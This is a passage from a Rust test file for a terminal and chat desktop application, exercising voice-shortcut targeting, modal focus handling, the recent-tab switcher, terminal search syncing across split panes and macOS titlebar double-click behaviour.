    let sid = SessionId(8810);
    let key = (HostId::Local, sid);
    let pane = layout_of(&view, cx).active_tab().focused;

    // 1. Cached `chat.inputs` on a terminal pane (not in chat view) must NOT become voice target.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, sid, ours, cx);
            s.layout.set_session(pane, sid);
            s.voice.pipito_ready = true;
            s.voice.shortcut_loaded = true;
            s.voice.shortcut = "Alt+Shift+Space".into();
            let _ = s.ensure_chat_input(key.clone(), window, cx);
            s.layout.set_chat_view(pane, false);
            window.focus(&s.focus, cx);
            assert!(!s.is_pane_chat_view(pane, cx));
            assert!(s.chat.inputs.contains_key(&key));
            assert!(
                s.focused_voice_target(window, cx).is_none(),
                "terminal pane with cached chat.inputs must not be targeted by voice shortcut"
            );
        });
    });
    cx.run_until_parked();

    cx.simulate_keystrokes("alt-shift-space");
    cx.run_until_parked();
    cx.update(|window, cx| {
        let s = view.read(cx);
        assert!(matches!(s.voice.phase, VoicePhase::Idle));
        assert!(
            s.focus.is_focused(window),
            "voice shortcut on terminal pane must not steal focus"
        );
    });

    // 2. Switch to chat view -> voice target resolves, but Jump / QuickOpen / Dashboard block it.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_chat_view(pane, true);
            window.focus(&s.focus, cx);
            assert_eq!(
                s.focused_voice_target(window, cx),
                Some(VoiceComposerTarget::Chat(key.clone()))
            );
            s.toggle_jump(window, cx);
            assert!(s.jump.is_some());
            assert!(s.has_workspace_focus_blocker());
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("alt-shift-space");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            matches!(s.voice.phase, VoicePhase::Idle),
            "Jump palette must block voice shortcut"
        );
    });

    // QuickOpen blocks voice shortcut.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.jump = None;
            s.toggle_quick_open(window, cx);
            assert!(s.files.has_quick_open());
            assert!(s.has_workspace_focus_blocker());
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("alt-shift-space");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            matches!(s.voice.phase, VoicePhase::Idle),
            "QuickOpen must block voice shortcut"
        );
    });

    // Dashboard blocks voice shortcut.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.files.close_quick_open();
            s.on_dashboard(&super::popout::DashboardPopout, window, cx);
            assert!(s.dashboard.is_some());
            assert!(s.has_workspace_focus_blocker());
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("alt-shift-space");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            matches!(s.voice.phase, VoicePhase::Idle),
            "Dashboard must block voice shortcut"
        );
    });

    // 3. Focused bot group with active composer resolves as VoiceComposerTarget::Group fallback.
    let group_key = GroupRoomKey {
        host: HostId::Local,
        group_id: "grp-voice".into(),
        thread_id: None,
    };
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.close_dashboard(Some(window), cx);
            let grp = BotGroupChat {
                id: "grp-voice".into(),
                name: "Voice Crew".into(),
                bot_ids: Vec::new(),
                description: String::new(),
                created_at_ms: 1,
                updated_at_ms: 1,
            };
            s.sidebar_groups = vec![crate::shell::bot_section::SidebarGroup {
                host: HostId::Local,
                summary: BotGroupSummary {
                    group: grp,
                    reply_audience: BotGroupReplyAudience::All,
                    threads: Vec::new(),
                    latest_message: None,
                    active_turns: Vec::new(),
                },
            }];
            s.layout.new_tab();
            let gp = s.layout.focused().unwrap();
            s.layout.set_group_pane(
                gp,
                Some(krill_app_core::layout::GroupPaneTarget {
                    group_id: "grp-voice".into(),
                    thread_id: None,
                }),
            );
            s.bot_ui
                .group_chat
                .rooms
                .insert(group_key.clone(), RoomState::default());
            let _ = s.ensure_group_composer(&group_key, window, cx);
            window.focus(&s.focus, cx);
            assert_eq!(
                s.focused_voice_target(window, cx),
                Some(VoiceComposerTarget::Group(group_key.clone()))
            );
        });
    });
}

/// SHELL-10a, 10b, 10c, 10d: Modal focus isolation, CommandPalette/Jump mode switching & refocus,
/// MRU switcher Escape/backdrop/dashboard/workspace delegation, and panel persistence/refocus.
#[gpui::test]
fn shell10_modal_isolation_palette_modes_mru_switcher_and_panel_persistence(
    cx: &mut TestAppContext,
) {
    use krill_app_core::diff::PanelTab;
    use krill_app_core::hosts::HostId;
    use krill_app_core::jump::Mode;
    use krill_proto::bots::{BotGroupChat, BotGroupReplyAudience, BotGroupSummary};

    let (view, cx) = open(cx, state_path("shell10-focus-mru-panels"));
    cx.update(|window, _| window.activate_window());
    let (ours_a, _theirs_a) = UnixStream::pair().unwrap();
    let (ours_b, _theirs_b) = UnixStream::pair().unwrap();
    let pane_a = layout_of(&view, cx).active_tab().focused;

    let (pane_b, chat_key_b) = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane_a, SessionId(9010), ours_a, cx);
            s.layout.set_session(pane_a, SessionId(9010));
            s.layout.new_tab();
            let pane_b = s.layout.focused().unwrap();
            s.attach_test(pane_b, SessionId(9011), ours_b, cx);
            s.layout.set_session(pane_b, SessionId(9011));
            let key_b = (HostId::Local, SessionId(9011));
            s.layout.set_chat_view(pane_b, true);
            (pane_b, key_b)
        })
    });
    cx.run_until_parked();

    // 10a: `Cmd+F` (`toggle_search`) over Artifacts modal must NOT open invisible terminal search.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.layout.activate(0);
            s.layout.focus(pane_a);
            s.open_artifacts(Some(window), cx);
            assert!(s.page_open());
            assert!(s.settings().is_none());
            s.toggle_search(window, cx);
            assert!(
                s.search.is_none(),
                "toggle_search over Artifacts modal must be a no-op"
            );
        });
    });

    // 10b: `toggle_command_palette` closes `page_open()`, switches cleanly with `toggle_jump`,
    // and refocuses non-terminal (chat) pane on dismiss/toggle-close.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.layout.activate(1);
            s.layout.focus(pane_b);
            let _ = s.ensure_chat_input(chat_key_b.clone(), window, cx);
            s.toggle_command_palette(window, cx);
            assert!(
                !s.page_open(),
                "Cmd+Shift+P must close open Artifacts modal"
            );
            assert_eq!(
                s.jump.as_ref().map(|(p, _)| p.read(cx).mode()),
                Some(Mode::Commands)
            );
            // Cmd+J switches Commands -> Jump instead of dismissing.
            s.toggle_jump(window, cx);
            assert_eq!(
                s.jump.as_ref().map(|(p, _)| p.read(cx).mode()),
                Some(Mode::Jump)
            );
            // Cmd+Shift+P switches Jump -> Commands.
            s.toggle_command_palette(window, cx);
            assert_eq!(
                s.jump.as_ref().map(|(p, _)| p.read(cx).mode()),
                Some(Mode::Commands)
            );
            // Cmd+Shift+P again closes Commands palette and schedules non-terminal refocus.
            s.toggle_command_palette(window, cx);
            assert!(s.jump.is_none());
            assert!(s.files.refocus);
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let s = view.read(cx);
        let composer = &s.chat.inputs[&chat_key_b].0;
        assert!(
            composer.read(cx).focus_handle(cx).is_focused(window),
            "closing command palette over Chat pane must return focus to chat composer"
        );
    });

    // Dismiss via `on_palette_event(Event::Dismiss)` also returns focus to chat composer.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.toggle_jump(window, cx);
            let palette = s.jump.as_ref().unwrap().0.clone();
            s.on_palette_event(&palette, &jump::Event::Dismiss, window, cx);
            assert!(s.files.refocus);
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let s = view.read(cx);
        let composer = &s.chat.inputs[&chat_key_b].0;
        assert!(
            composer.read(cx).focus_handle(cx).is_focused(window),
            "dismissing Jump palette over Chat pane must return focus to chat composer"
        );
    });

    // 10c: MRU switcher Escape works while chat composer has focus, backdrop click cancels MRU,
    // Dashboard blocks NextRecentTab/PrevRecentTab, and `recent_pane_workspace` delegates to `pane_workspace`.
    cx.simulate_keystrokes("ctrl-tab");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.layout.mru_switching());
    });
    assert!(cx.debug_bounds("recent-tab-switcher-backdrop").is_some());

    // Escape while chat composer has focus cancels MRU via `Shell::capture_key_down`.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            !s.layout.mru_switching(),
            "Escape from focused chat composer must cancel active MRU switcher"
        );
    });

    // Reopen MRU switcher and click outside the card on backdrop -> cancels MRU.
    cx.simulate_keystrokes("ctrl-tab");
    cx.run_until_parked();
    let backdrop = cx
        .debug_bounds("recent-tab-switcher-backdrop")
        .expect("MRU backdrop must render");
    let click_outside = gpui::point(backdrop.left() + px(8.), backdrop.top() + px(8.));
    cx.simulate_click(click_outside, gpui::Modifiers::default());
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            !s.layout.mru_switching(),
            "clicking MRU backdrop outside card must cancel MRU switcher"
        );
    });

    // Dashboard blocks `NextRecentTab` and `PrevRecentTab`.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.on_dashboard(&super::popout::DashboardPopout, window, cx);
        });
    });
    cx.run_until_parked();
    cx.dispatch_action(NextRecentTab);
    cx.dispatch_action(PrevRecentTab);
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            !s.layout.mru_switching(),
            "NextRecentTab/PrevRecentTab must be blocked while Dashboard is open"
        );
    });
    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.close_dashboard(Some(window), cx));
    });
    cx.run_until_parked();

    // 10d: `toggle_explorer` persists panel state and refocuses on collapse;
    // `toggle_workspace_search` closes Settings before bot/group check.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.panel_collapsed = true;
            s.layout.panel_collapsed = true;
            s.toggle_explorer(window, cx);
            assert!(!s.panel_collapsed);
            assert!(!s.layout.panel_collapsed);
            assert_eq!(s.layout.panel_tab(), PanelTab::Files);

            // Second toggle_explorer collapses, persists, and schedules refocus back to Chat composer.
            s.toggle_explorer(window, cx);
            assert!(s.panel_collapsed);
            assert!(s.layout.panel_collapsed);
            assert!(s.files.refocus);
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let s = view.read(cx);
        assert!(
            s.chat.inputs[&chat_key_b]
                .0
                .read(cx)
                .focus_handle(cx)
                .is_focused(window),
            "collapsing Explorer panel must return focus to chat composer"
        );
    });

    // `toggle_workspace_search` while Settings is open over a group pane closes Settings
    // and does NOT open the right panel to Search.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let grp = BotGroupChat {
                id: "grp-search-guard".into(),
                name: "Guard Crew".into(),
                bot_ids: Vec::new(),
                description: String::new(),
                created_at_ms: 1,
                updated_at_ms: 1,
            };
            s.sidebar_groups = vec![crate::shell::bot_section::SidebarGroup {
                host: HostId::Local,
                summary: BotGroupSummary {
                    group: grp,
                    reply_audience: BotGroupReplyAudience::All,
                    threads: Vec::new(),
                    latest_message: None,
                    active_turns: Vec::new(),
                },
            }];
            s.layout.new_tab();
            let gp = s.layout.focused().unwrap();
            s.layout.set_group_pane(
                gp,
                Some(krill_app_core::layout::GroupPaneTarget {
                    group_id: "grp-search-guard".into(),
                    thread_id: None,
                }),
            );
            // Also verify 10c `recent_pane_workspace` delegates to `pane_workspace` for group panes.
            let expected_ws = s.pane_workspace(gp, cx).unwrap();
            assert_eq!(
                expected_ws.folder,
                std::path::PathBuf::from("/.krill-group/grp-search-guard")
            );
            let recent_panes = s.recent_panes(cx);
            assert_eq!(
                recent_panes,
                vec![gp],
                "MRU current-workspace filter must isolate group pane via pane_workspace"
            );

            s.panel_collapsed = true;
            s.layout.panel_collapsed = true;
            s.open_settings(
                krill_app_core::settings::AdminTab::Appearance,
                Some(window),
                cx,
            );
            assert!(s.page_open());
            s.toggle_workspace_search(window, cx);
            assert!(
                !s.page_open(),
                "Cmd+Shift+F must close Settings modal first"
            );
            assert!(
                s.panel_collapsed,
                "Cmd+Shift+F must NOT open Search panel on a group page after closing Settings"
            );
        });
    });
}

#[gpui::test]
fn voice_transcription_uses_rebound_target_and_fails_when_composer_missing(
    cx: &mut TestAppContext,
) {
    use crate::shell::voice::{VoiceComposerTarget, VoiceFinishKind, VoicePhase};
    use krill_app_core::hosts::HostId;
    use krill_proto::voice::VoiceTranscribeResult;

    let (view, cx) = open(cx, state_path("voice-rebound-target"));
    let k1 = (HostId::Local, SessionId(301));
    let k2 = (HostId::Local, SessionId(302));
    let k_missing = (HostId::Local, SessionId(303));

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let input1 = s.ensure_chat_input(k1.clone(), window, cx);
            let input2 = s.ensure_chat_input(k2.clone(), window, cx);

            // Dictation started on k1, then session rebound to k2 before transcription finished.
            s.voice.phase = VoicePhase::Transcribing {
                session_id: 7,
                target: VoiceComposerTarget::Chat(k1.clone()),
            };
            s.voice.rebind_target(
                &VoiceComposerTarget::Chat(k1.clone()),
                &VoiceComposerTarget::Chat(k2.clone()),
            );

            s.finish_voice_transcription(
                7,
                Ok(VoiceTranscribeResult {
                    silence: false,
                    raw: "hello rebound".into(),
                    text: "hello rebound".into(),
                    refined: false,
                    refine_error: None,
                    asr_ms: 10,
                    refine_ms: 0,
                }),
                window,
                cx,
            );

            assert_eq!(
                input1.read(cx).value().as_ref(),
                "",
                "old pre-rebind composer must stay untouched"
            );
            assert_eq!(
                input2.read(cx).value().as_ref(),
                "hello rebound",
                "transcription must be inserted into the rebound composer"
            );
            assert_eq!(
                s.voice
                    .last_dictated
                    .get(&VoiceComposerTarget::Chat(k2.clone()))
                    .map(String::as_str),
                Some("hello rebound"),
                "last_dictated feedback tracking must key under the rebound target"
            );
            assert!(
                matches!(
                    s.voice.phase,
                    VoicePhase::Finished {
                        kind: VoiceFinishKind::Done,
                        ..
                    }
                ),
                "successful insertion must flash Done"
            );

            // If target composer no longer exists when transcription finishes, flash Fail (not Done).
            s.voice.phase = VoicePhase::Transcribing {
                session_id: 8,
                target: VoiceComposerTarget::Chat(k_missing.clone()),
            };
            s.finish_voice_transcription(
                8,
                Ok(VoiceTranscribeResult {
                    silence: false,
                    raw: "lost speech".into(),
                    text: "lost speech".into(),
                    refined: false,
                    refine_error: None,
                    asr_ms: 10,
                    refine_ms: 0,
                }),
                window,
                cx,
            );
            assert!(
                matches!(
                    s.voice.phase,
                    VoicePhase::Finished {
                        kind: VoiceFinishKind::Fail,
                        ..
                    }
                ),
                "missing target composer must flash Fail instead of falsely reporting Done"
            );
            assert!(
                !s.voice
                    .last_dictated
                    .contains_key(&VoiceComposerTarget::Chat(k_missing)),
                "missing target composer must not record last_dictated"
            );
        });
    });
}

/// TERM-UI-1: Korean IME preedit after scrolling up and clearing selection must clear
/// `selection_text` so `Live::selected_text()` is `None` and `Ctrl+C` sends SIGINT (`\x03`).
#[gpui::test]
fn ime_preedit_after_selection_clears_selection_text_so_ctrl_c_sends_sigint(
    cx: &mut TestAppContext,
) {
    use gpui::EntityInputHandler as _;
    use krill_proto::screen::Msg as _;

    let (view, cx) = open(cx, state_path("term-ui-1-ime-selection"));
    let (ours, mut peer) = UnixStream::pair().unwrap();
    peer.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    let pane = view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.layout.set_session(pane, SessionId(801));
        s.attach_test(pane, SessionId(801), ours, cx);
        let live = s.live.get_mut(&pane).unwrap();
        live.selection = Some(Anchored {
            anchor: (0, 0),
            head: (0, 4),
            block: false,
        });
        live.selection_text = Some("stale-selection".into());
        assert_eq!(live.selected_text().as_deref(), Some("stale-selection"));
        pane
    });

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            // Start Korean IME preedit, then cancel it (empty preedit) so no commit bytes are sent.
            s.replace_and_mark_text_in_range(None, "한", None, window, cx);
            assert!(
                s.live[&pane].selection.is_none(),
                "IME preedit must clear selection"
            );
            assert!(
                s.live[&pane].selection_text.is_none(),
                "IME preedit must clear selection_text too (not leave zombie copy text)"
            );
            assert_eq!(s.live[&pane].selected_text(), None);
            s.replace_and_mark_text_in_range(None, "", None, window, cx);
        });
    });

    // Even if selection is absent while selection_text was somehow populated, selected_text() must gate on selection.
    view.update(cx, |s, _| {
        let live = s.live.get_mut(&pane).unwrap();
        live.selection = None;
        live.selection_text = Some("orphan".into());
        assert_eq!(
            live.selected_text(),
            None,
            "selected_text() must gate on active selection"
        );
    });

    // Ctrl+C must send SIGINT (\x03) to PTY rather than copying zombie selection_text.
    cx.simulate_keystrokes("ctrl-c");
    let (kind, body) = ipc::read_frame(&mut peer).unwrap().unwrap();
    assert_eq!(
        krill_proto::input::Input::decode(kind, &body)
            .unwrap()
            .bytes,
        b"\x03"
    );
}

/// TERM-UI-2: a disconnected live pane with an existing session renders a non-destructive
/// `pane-error` strip and stops cursor blink until re-linked.
#[gpui::test]
fn disconnected_live_pane_renders_error_strip_and_stops_cursor_blink(cx: &mut TestAppContext) {
    use krill_proto::screen::{CursorShape, CursorStyle, Op, Revision, Seq, encode_update};

    let (view, cx) = open(cx, state_path("term-ui-2-live-error"));
    let (ours, _peer) = UnixStream::pair().unwrap();
    let pane = view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.layout.set_session(pane, SessionId(802));
        s.attach_test(pane, SessionId(802), ours, cx);
        let init = encode_update(
            Revision(1),
            Seq(0),
            vec![
                Op::Reset {
                    cols: 40,
                    lines: 10,
                },
                Op::CursorStyle(CursorStyle {
                    shape: CursorShape::Bar,
                    blink: true,
                }),
            ],
        )
        .unwrap();
        let (kind, body) = ipc::read_frame(&mut &init[0][..]).unwrap().unwrap();
        s.on_frame(pane, kind, &body, cx);
        s.sync_cursor_blink(true, cx);
        assert!(s.live[&pane].pane.is_linked());
        assert!(s.cursor_blink.is_some());

        // Simulate disconnect: session remains present, pane is unlinked, and error is recorded.
        let live = s.live.get_mut(&pane).unwrap();
        live.pane.unlink();
        live.error = Some("remote host disconnected".into());
        s.sync_cursor_blink(true, cx);
        assert!(
            s.cursor_blink.is_none(),
            "cursor blink must stop while focused pane is unlinked"
        );
        cx.notify();
        pane
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("pane-error").is_some(),
        "live pane with session + error must render non-destructive pane-error strip"
    );
    view.read_with(cx, |s, _| {
        assert_eq!(s.live[&pane].pane.session(), Some(SessionId(802)));
    });
}

/// TERM-UI-3: `SplitLauncher` panes are not terminal panes and `sync()` prunes any stale
/// `Live` entry on a split-launcher or file pane.
#[gpui::test]
fn split_launcher_is_not_terminal_pane_and_sync_prunes_stale_live_entry(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("term-ui-3-split-launcher"));
    let (ours, _peer) = UnixStream::pair().unwrap();
    view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.attach_test(pane, SessionId(803), ours, cx);
        assert!(s.is_terminal_pane(pane));
        assert!(s.live.contains_key(&pane));

        // Convert pane into a SplitLauncher: must stop counting as terminal and be pruned by sync().
        s.register_split_launcher(pane, None, None);
        assert!(
            !s.is_terminal_pane(pane),
            "SplitLauncher pane must not be treated as a terminal pane"
        );
        s.sync(cx);
        assert!(
            !s.live.contains_key(&pane),
            "sync() must prune stale Live entry for SplitLauncher pane"
        );

        // File pane must also not keep a stale Live entry after sync().
        let file_pane = s
            .layout
            .open_file(std::path::PathBuf::from("/tmp/term-ui-3-file.rs"));
        s.live
            .insert(file_pane, Live::new(cx.spawn(async |_, _| {})));
        assert!(!s.is_terminal_pane(file_pane));
        s.sync(cx);
        assert!(
            !s.live.contains_key(&file_pane),
            "sync() must prune stale Live entry for file pane"
        );
    });
}

/// TERM-UI-6: dismissing Find Bar clears search across ALL split panes, switching pane focus
/// syncs Find Bar status/options, and `ClearPane` (`Cmd+K`) clears the Find Bar result.
#[gpui::test]
fn search_dismiss_clears_all_panes_and_focus_or_clear_pane_syncs_find_bar(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::search::{Direction, Hit, SearchResult, Snapshot, Source as SearchSource};

    let row_cells = |text: &str| -> Vec<Cell> {
        text.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    };

    let (view, cx) = open(cx, state_path("term-ui-6-search-sync"));
    let (ours_a, _peer_a) = UnixStream::pair().unwrap();
    let (ours_b, _peer_b) = UnixStream::pair().unwrap();

    let (pane_a, pane_b, bar) = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let pane_a = s.layout.focused().unwrap();
            s.layout.set_session(pane_a, SessionId(804));
            s.attach_test(pane_a, SessionId(804), ours_a, cx);
            s.change(true, cx, |l| {
                l.split(Axis::Horizontal);
            });
            let pane_b = s.layout.focused().unwrap();
            s.layout.set_session(pane_b, SessionId(805));
            s.attach_test(pane_b, SessionId(805), ours_b, cx);

            // Feed screens + search results to both panes.
            for pane in [pane_a, pane_b] {
                let init = encode_update(
                    Revision(1),
                    Seq(0),
                    vec![
                        Op::Reset { cols: 40, lines: 5 },
                        Op::Line {
                            line: 0,
                            cells: row_cells("needle match here"),
                        },
                    ],
                )
                .unwrap();
                let (kind, body) = ipc::read_frame(&mut &init[0][..]).unwrap().unwrap();
                s.on_frame(pane, kind, &body, cx);
                let live = s.live.get_mut(&pane).unwrap();
                live.pane.set_searchable(true);
                live.pane.search("needle", Direction::Next);
                let res = SearchResult {
                    req: 1,
                    snapshot: Snapshot::default(),
                    total: if pane == pane_a { 3 } else { 1 },
                    hit: Some(Hit {
                        index: 0,
                        source: SearchSource::Hot,
                        row: 0,
                        total_rows: 1,
                        column: 0,
                        cols: 6,
                        cells: row_cells("needle match here"),
                    }),
                    wrapped: false,
                    stale: false,
                    incomplete: false,
                    approximate: false,
                };
                let frame = res.encode().unwrap();
                let (rk, rb) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
                s.on_frame(pane, rk, &rb, cx);
            }

            // Open search bar on pane_b (1 result), then focus pane_a (3 results).
            s.toggle_search(window, cx);
            let bar = s.search.as_ref().unwrap().0.clone();
            assert!(
                bar.read(cx).status().contains('1'),
                "bar initially shows focused pane_b count"
            );

            s.change(false, cx, |l| {
                l.focus(pane_a);
            });
            assert!(
                bar.read(cx).status().contains('3'),
                "focus change must sync Find Bar counter to newly focused pane_a"
            );
            (pane_a, pane_b, bar)
        })
    });
    cx.run_until_parked();

    // ClearPane (Cmd+K) on pane_a must clear its search result and sync Find Bar.
    cx.dispatch_action(ClearPane);
    cx.run_until_parked();
    view.read_with(cx, |_, cx| {
        assert_eq!(
            bar.read(cx).status(),
            "",
            "ClearPane must clear Find Bar status for focused pane"
        );
    });

    // Dismissing search bar via real Event::Dismiss must clear search highlights on BOTH pane_a AND pane_b!
    view.read_with(cx, |s, _| {
        assert!(s.live[&pane_b].pane.search_result().is_some());
    });
    cx.update(|_, cx| {
        bar.update(cx, |_, cx| {
            cx.emit(krill_app_core::search::Event::Dismiss);
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.search.is_none());
        assert!(
            s.live[&pane_a].pane.search_result().is_none()
                && s.live[&pane_b].pane.search_result().is_none(),
            "dismissing search must clear search state across all panes"
        );
    });

    // Opening Artifacts modal while search is active on a non-focused pane must clear ALL panes too.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.live
                .get_mut(&pane_b)
                .unwrap()
                .pane
                .search("needle", Direction::Next);
            let res = SearchResult {
                req: 2,
                snapshot: Snapshot::default(),
                total: 2,
                hit: Some(Hit {
                    index: 0,
                    source: SearchSource::Hot,
                    row: 0,
                    total_rows: 1,
                    column: 0,
                    cols: 6,
                    cells: row_cells("needle match here"),
                }),
                wrapped: false,
                stale: false,
                incomplete: false,
                approximate: false,
            };
            let frame = res.encode().unwrap();
            let (rk, rb) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            s.on_frame(pane_b, rk, &rb, cx);
            s.toggle_search(window, cx);
            assert!(s.live[&pane_b].pane.search_result().is_some());
            s.open_artifacts(Some(window), cx);
            assert!(s.search.is_none());
            assert!(
                s.live[&pane_b].pane.search_result().is_none(),
                "open_artifacts must clear search state across non-focused split panes too"
            );
        });
    });
}

/// TERM-UI-9: `workspace_closing` must not leak when closing one of two panes sharing a
/// session, and offline-host `workspace_closing` entries stay guarded while disconnected.
#[gpui::test]
fn workspace_closing_does_not_leak_for_shared_session_and_guards_offline_host(
    cx: &mut TestAppContext,
) {
    let (view, cx) = open(cx, state_path("term-ui-9-workspace-closing"));
    let remote = krill_app_core::hosts::HostId::Remote("offline-studio".into());
    let shared_sid = SessionId(806);
    let offline_sid = SessionId(807);

    view.update(cx, |s, cx| {
        // 1. Two panes sharing the same session: closing one must NOT add to workspace_closing.
        let pane_a = s.layout.focused().unwrap();
        s.layout.set_session(pane_a, shared_sid);
        s.change(true, cx, |l| {
            l.split(Axis::Horizontal);
        });
        let pane_b = s.layout.focused().unwrap();
        s.layout.set_session(pane_b, shared_sid);

        s.close_layout(cx, |l| {
            l.close_pane();
        });
        assert!(
            !s.workspace_closing
                .contains(&(krill_app_core::hosts::HostId::Local, shared_sid)),
            "closing one pane of a shared session must not mark the session workspace_closing"
        );

        // 2. Closing a pane on a disconnected remote host (no HostTarget) retains workspace_closing
        //    to prevent stale offline snapshots from resurrecting the tab, and surfaces notice.
        s.change(true, cx, |l| {
            l.split(Axis::Horizontal);
        });
        let remote_pane = s.layout.focused().unwrap();
        s.layout.set_host(remote_pane, remote.clone());
        s.layout.set_session(remote_pane, offline_sid);
        assert!(s.target_for_host(&remote).is_none());

        s.close_layout(cx, |l| {
            l.close_pane();
        });
        assert!(
            s.workspace_closing.contains(&(remote, offline_sid)),
            "disconnected remote close retains workspace_closing until host reconnects or user reopens"
        );
        assert!(s.notice.is_some());

        // 3. Closing a local pane while Link::Down guards against stale snapshots, and local
        //    daemon reconnect (`set_link(Link::Up)`) prunes `HostId::Local` from workspace_closing.
        let local_sid = SessionId(808);
        s.link = Link::Down;
        s.workspace_closing
            .insert((krill_app_core::hosts::HostId::Local, local_sid));
        s.set_link(Link::Up, cx);
        assert!(
            !s.workspace_closing
                .contains(&(krill_app_core::hosts::HostId::Local, local_sid)),
            "local daemon reconnect must prune HostId::Local from workspace_closing"
        );
    });
}

#[cfg(target_os = "macos")]
#[gpui::test]
fn macos_titlebar_double_click_covers_empty_regions_and_ignores_interactive_controls(
    cx: &mut TestAppContext,
) {
    let double_click = |cx: &mut gpui::VisualTestContext, pos: gpui::Point<Pixels>| {
        for click_count in 1..=2 {
            cx.simulate_event(gpui::MouseDownEvent {
                button: MouseButton::Left,
                position: pos,
                modifiers: gpui::Modifiers::none(),
                click_count,
                first_mouse: false,
            });
            cx.simulate_event(gpui::MouseUpEvent {
                button: MouseButton::Left,
                position: pos,
                modifiers: gpui::Modifiers::none(),
                click_count,
            });
        }
        cx.run_until_parked();
    };

    let (view, cx) = open(cx, state_path("macos-titlebar-doubleclick"));
    cx.simulate_resize(gpui::size(px(1400.), px(800.)));
    cx.run_until_parked();

    let count =
        |cx: &mut gpui::VisualTestContext| cx.read(krill_app_core::ui::titlebar_double_click_count);
    let moves =
        |cx: &mut gpui::VisualTestContext| cx.read(krill_app_core::ui::titlebar_window_move_count);

    assert_eq!(count(cx), 0);

    // 1. Sidebar titlebar: empty drag area and brand title trigger titlebar double-click.
    let sidebar_bar = cx.debug_bounds("sidebar-titlebar").unwrap();
    let toggle_sidebar = cx.debug_bounds("toggle-sidebar").unwrap();
    let hist_prev = cx.debug_bounds("sidebar-history-prev").unwrap();
    let sidebar_empty = gpui::point(
        (toggle_sidebar.right() + hist_prev.left()) / 2.,
        sidebar_bar.center().y,
    );
    double_click(cx, sidebar_empty);
    assert_eq!(count(cx), 1, "sidebar titlebar empty drag region must zoom");

    let brand = cx.debug_bounds("titlebar-brand-mark").unwrap();
    double_click(cx, brand.center());
    assert_eq!(count(cx), 2, "sidebar brand title must zoom");

    // 2. Sidebar interactive buttons (disabled history button & toggle-sidebar) must NOT trigger.
    double_click(cx, hist_prev.center());
    assert_eq!(
        count(cx),
        2,
        "disabled sidebar-history-prev button must not trigger titlebar double-click"
    );
    double_click(cx, toggle_sidebar.center());
    assert_eq!(
        count(cx),
        2,
        "toggle-sidebar double-click must not trigger titlebar double-click"
    );
    // Ensure sidebar is expanded again for subsequent checks.
    view.update(cx, |s, cx| {
        if s.sidebar_collapsed {
            s.toggle_sidebar(cx);
        }
    });
    cx.run_until_parked();

    // 3. Center titlebar: empty TabBar space right of last tab AND titlebar-drag both trigger.
    let tab0 = cx.debug_bounds("session-tab-0").unwrap();
    let overflow = cx.debug_bounds("tab-overflow-menu").unwrap();
    let tabbar_empty = gpui::point((tab0.right() + overflow.left()) / 2., tab0.center().y);
    double_click(cx, tabbar_empty);
    assert_eq!(
        count(cx),
        3,
        "empty space inside TabBar right of last tab must trigger titlebar double-click"
    );

    let drag_strip = cx.debug_bounds("titlebar-drag").unwrap();
    double_click(cx, drag_strip.center());
    assert_eq!(
        count(cx),
        4,
        "titlebar-drag strip must trigger titlebar double-click"
    );

    // 4. Center titlebar interactive controls must NOT trigger titlebar double-click.
    double_click(cx, tab0.center());
    assert_eq!(
        count(cx),
        4,
        "double-clicking a session tab must rename it without zooming the window"
    );
    // Dismiss tab rename modal before testing toolbar buttons.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();

    let new_tab = cx.debug_bounds("new-tab").unwrap();
    double_click(cx, new_tab.center());
    assert_eq!(
        count(cx),
        4,
        "rapidly clicking new-tab (+) must not trigger titlebar double-click"
    );

    let overflow_btn = cx.debug_bounds("tab-overflow-menu").unwrap();
    double_click(cx, overflow_btn.center());
    assert_eq!(
        count(cx),
        4,
        "tab-overflow-menu button must not trigger titlebar double-click"
    );
    cx.simulate_keystrokes("escape");
